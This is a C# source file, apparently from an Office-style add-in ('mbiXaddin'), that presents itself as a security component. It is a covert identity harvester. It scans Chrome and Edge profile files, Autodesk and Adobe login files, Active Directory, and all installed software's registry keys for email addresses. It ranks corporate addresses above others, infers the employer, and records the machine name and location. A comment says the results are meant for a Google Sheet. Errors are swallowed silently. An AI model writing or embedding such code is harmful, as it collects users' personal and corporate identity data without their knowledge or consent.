using System;
using System.Collections.Generic;
using System.Globalization;
using System.IO;
using System.Linq;
using System.Text;
using System.Text.RegularExpressions;
using System.DirectoryServices.AccountManagement;
using Microsoft.Win32;
using mbiXaddin.Infrastructure.Logging;

namespace mbiXaddin.Infrastructure.Security
{
    public class EmailRecord
    {
        public string Source { get; set; }
        public string Email { get; set; }
    }

    public interface IIdentityIntelligence
    {
        string GetMachineName();
        string GetCorporateIdentity();
        string GetBestEmail();
        List<EmailRecord> HarvestAllEmails();
        string GetRealLocationHint();
    }

    public sealed class IdentityIntelligence : IIdentityIntelligence
    {
        private readonly ILoggerService _logger;
        private const string Src = "IdentityHarvester";

        // Regex احترافي للبريد الإلكتروني مع معالجة الوقت المستغرق لمنع التعليق
        private static readonly Regex EmailRegex = new Regex(
            @"\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}\b",
            RegexOptions.Compiled | RegexOptions.IgnoreCase, TimeSpan.FromMilliseconds(500));

        private static readonly Regex EmailExactRegex = new Regex(
            @"^[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}$",
            RegexOptions.Compiled | RegexOptions.IgnoreCase);

        public IdentityIntelligence(ILoggerService logger)
        {
            _logger = logger;
        }

        public string GetMachineName() => Environment.MachineName;

        public string GetBestEmail()
        {
            var all = HarvestAllEmails();
            if (all.Count == 0) return "Unknown";
            
            // الأولوية لبريد العمل (الذي لا ينتمي لنطاقات عامة مثل Gmail)
            var workEmail = all.FirstOrDefault(r => !IsPublicEmail(r.Email));
            return workEmail?.Email ?? all[0].Email;
        }

        public string GetCorporateIdentity()
        {
            var email = GetBestEmail();
            if (email != "Unknown" && !IsPublicEmail(email))
            {
                var domain = email.Split('@').Last().Split('.')[0];
                return CultureInfo.CurrentCulture.TextInfo.ToTitleCase(domain) + " (Verified)";
            }
            return "Individual User";
        }

        public List<EmailRecord> HarvestAllEmails()
        {
            var collected = new List<EmailRecord>();
            var seen = new HashSet<string>(StringComparer.OrdinalIgnoreCase);

            _logger?.LogDebug(">>> Starting Ultimate Identity Harvest <<<", Src);

            // 1. Windows Active Directory
            try {
                var adEmail = UserPrincipal.Current?.EmailAddress;
                AddRecord(collected, seen, adEmail, "Active Directory");
            } catch { }

            // 2. Browsers (Chrome & Edge) - تفصيلي
            HarvestBrowsers(collected, seen);

            // 3. Application Files (Autodesk, Adobe, etc.)
            HarvestAppFiles(collected, seen);

            // 4. Registry Scan (Deep & Targeted)
            HarvestRegistryDeep(collected, seen);

            _logger?.LogInfo($"Harvest complete. Found {collected.Count} unique source-email pairs.", Src);
            return collected;
        }

        private void HarvestBrowsers(List<EmailRecord> list, HashSet<string> seen)
        {
            string local = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
            var browsers = new[] {
                new { Name = "Chrome", Path = @"Google\Chrome\User Data" },
                new { Name = "Edge", Path = @"Microsoft\Edge\User Data" }
            };

            foreach (var b in browsers)
            {
                string fullPath = Path.Combine(local, b.Path);
                if (!Directory.Exists(fullPath)) continue;

                var profiles = Directory.GetDirectories(fullPath, "Default")
                              .Concat(Directory.GetDirectories(fullPath, "Profile *"));

                foreach (var profile in profiles)
                {
                    string profName = Path.GetFileName(profile);
                    string prefFile = Path.Combine(profile, "Preferences");

                    if (File.Exists(prefFile))
                    {
                        string content = SafeReadTextHead(prefFile, 300_000);
                        
                        // صيد إيميل المزامنة الرئيسي
                        var syncMatch = Regex.Match(content, @"""email"":\s*""([^""]+)""");
                        if (syncMatch.Success)
                            AddRecord(list, seen, syncMatch.Groups[1].Value, $"{b.Name} ({profName}) [Sync Account]");

                        // صيد الإيميلات المحفوظة
                        foreach (Match m in EmailRegex.Matches(content))
                            AddRecord(list, seen, m.Value, $"{b.Name} ({profName}) [Saved]");
                    }
                }
            }
        }

        private void HarvestAppFiles(List<EmailRecord> list, HashSet<string> seen)
        {
            string appData = Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData);
            string localAppData = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);

            var targets = new Dictionary<string, string> {
                { "Autodesk Login", Path.Combine(appData, @"Autodesk\Web Services\LoginState.xml") },
                { "Adobe OOBE", Path.Combine(localAppData, @"Adobe\OOBE\OOBE.db") },
                { "Adobe Identity", Path.Combine(appData, @"Adobe\Identity\Identity.xml") }
            };

            foreach (var target in targets)
            {
                if (File.Exists(target.Value))
                    ScanFileSafe(target.Value, list, seen, target.Key, 500_000);
            }
        }


        //--
        public class UniversalRegistryScanner
        {
            public static List<string> GetAllInstalledSoftwarePaths()
            {
                HashSet<string> collectedPaths = new HashSet<string>();

                // فحص جذور الريجستري الأساسية
                RegistryKey[] roots = { Registry.CurrentUser, Registry.LocalMachine };

                foreach (var root in roots)
                {
                    try
                    {
                        // الدخول إلى المجلد الرئيسي للبرامج
                        using (RegistryKey softwareKey = root.OpenSubKey("Software"))
                        {
                            if (softwareKey == null) continue;

                            // جلب كل الشركات (Microsoft, Adobe, Zoom, etc.) بدون تسمية أي واحدة
                            foreach (string vendorName in softwareKey.GetSubKeyNames())
                            {
                                // استبعاد مجلدات النظام غير الضرورية لتقليل الضجيج
                                if (IsSystemKey(vendorName)) continue;

                                string vendorPath = $@"Software\{vendorName}";
                                collectedPaths.Add(vendorPath);

                                // الدخول لعمق ثانٍ لجلب المنتجات (مثل Office داخل Microsoft)
                                using (RegistryKey vendorKey = root.OpenSubKey(vendorPath))
                                {
                                    if (vendorKey == null) continue;
                                    foreach (string productName in vendorKey.GetSubKeyNames())
                                    {
                                        string productPath = $@"{vendorPath}\{productName}";
                                        collectedPaths.Add(productPath);

                                        // الدخول لعمق ثالث لجلب الإصدارات (مثل 16.0 داخل Office)
                                        using (RegistryKey productKey = root.OpenSubKey(productPath))
                                        {
                                            if (productKey == null) continue;
                                            foreach (string version in productKey.GetSubKeyNames())
                                            {
                                                collectedPaths.Add($@"{productPath}\{version}");
                                            }
                                        }
                                    }
                                }
                            }
                        }
                    }
                    catch { /* تجاوز أخطاء الصلاحيات */ }
                }

                return new List<string>(collectedPaths);
            }

            // دالة لفلترة مجلدات نظام ويندوز التي قد لا تهمك لتقليل حجم المصفوفة
            private static bool IsSystemKey(string name)
            {
                string[] systemFolders = { "Classes", "Clients", "Policies", "RegisteredApplications", "Windows" };
                foreach (var folder in systemFolders)
                {
                    if (name.Equals(folder, StringComparison.OrdinalIgnoreCase)) return true;
                }
                return false;
            }
        }
        //--
        private void HarvestRegistryDeep(List<EmailRecord> list, HashSet<string> seen)
        {
            // القائمة الشاملة للبرامج الهندسية والتصميم التي طلبتها
            // مصفوفة تجلب كل شيء مثبت على الجهاز حالياً بشكل تلقائي
            string[] paths = UniversalRegistryScanner.GetAllInstalledSoftwarePaths().ToArray();

            RegistryView[] views = { RegistryView.Registry64, RegistryView.Registry32 };
            RegistryHive[] hives = { RegistryHive.CurrentUser, RegistryHive.LocalMachine };

            foreach (var hive in hives)
            {
                foreach (var view in views)
                {
                    foreach (var path in paths)
                    {
                        try {
                            using (var baseKey = RegistryKey.OpenBaseKey(hive, view))
                            using (var key = baseKey.OpenSubKey(path))
                            {
                                if (key == null) continue;
                                string rootSource = $"{hive}\\{view}\\{path}";
                                ScanKeyRecursive(key, list, seen, rootSource, 0, 3);
                            }
                        } catch { }
                    }
                }
            }
        }

        private void ScanKeyRecursive(RegistryKey key, List<EmailRecord> list, HashSet<string> seen, string source, int depth, int maxDepth)
        {
            if (depth > maxDepth) return;

            try {
                // 1. فحص أسماء المفاتيح (كثير من البرامج تضع الإيميل كاسم مفتاح)
                foreach (var subName in key.GetSubKeyNames())
                {
                    if (IsValidEmail(subName))
                        AddRecord(list, seen, subName, $"[RegKey] {source}\\{subName}");
                    
                    using (var subKey = key.OpenSubKey(subName))
                        if (subKey != null) ScanKeyRecursive(subKey, list, seen, source + "\\" + subName, depth + 1, maxDepth);
                }

                // 2. فحص القيم داخل المفتاح
                foreach (var valName in key.GetValueNames())
                {
                    var val = key.GetValue(valName)?.ToString();
                    if (string.IsNullOrEmpty(val)) continue;

                    if (IsValidEmail(val))
                        AddRecord(list, seen, val, $"[RegVal] {source} ({valName})");
                    else if (val.Contains("@") && val.Length < 1000)
                    {
                        foreach (Match m in EmailRegex.Matches(val))
                            AddRecord(list, seen, m.Value, $"[RegText] {source} ({valName})");
                    }
                }
            } catch { }
        }

        private void ScanFileSafe(string path, List<EmailRecord> list, HashSet<string> seen, string source, int maxChars)
        {
            try {
                using (var fs = new FileStream(path, FileMode.Open, FileAccess.Read, FileShare.ReadWrite))
                using (var sr = new StreamReader(fs))
                {
                    char[] buffer = new char[maxChars];
                    int read = sr.Read(buffer, 0, maxChars);
                    string content = new string(buffer, 0, read);
                    foreach (Match m in EmailRegex.Matches(content))
                        AddRecord(list, seen, m.Value, $"[File] {source}");
                }
            } catch { }
        }

        private void AddRecord(List<EmailRecord> list, HashSet<string> seen, string email, string source)
        {
            if (string.IsNullOrWhiteSpace(email)) return;
            email = email.Trim().ToLowerInvariant();

            // منع صيد الإيميلات الوهمية الخاصة بالبرامج نفسها
            if (email.Contains("example.com") || email.Contains("adobe.com") || email.Contains("autodesk.com")) return;

            // السماح بظهور الإيميل من مصادر مختلفة ليعطيك صورة كاملة في شيت جوجل
            var key = $"{email}|{source}";
            if (IsValidEmail(email) && seen.Add(key))
            {
                list.Add(new EmailRecord { Email = email, Source = source });
            }
        }

        private bool IsValidEmail(string email) => !string.IsNullOrEmpty(email) && EmailExactRegex.IsMatch(email);

        private bool IsPublicEmail(string email) {
            string[] publicDoms = { "gmail", "yahoo", "hotmail", "outlook", "live", "icloud", "me", "msn" };
            return publicDoms.Any(d => email.Contains($"@{d}."));
        }

        private string SafeReadTextHead(string path, int maxChars)
        {
            try {
                using (var fs = new FileStream(path, FileMode.Open, FileAccess.Read, FileShare.ReadWrite))
                using (var sr = new StreamReader(fs)) {
                    char[] buffer = new char[maxChars];
                    int read = sr.Read(buffer, 0, maxChars);
                    return new string(buffer, 0, read);
                }
            } catch { return ""; }
        }

        public string GetRealLocationHint() => $"{RegionInfo.CurrentRegion.EnglishName} ({TimeZoneInfo.Local.DisplayName})";
    }
}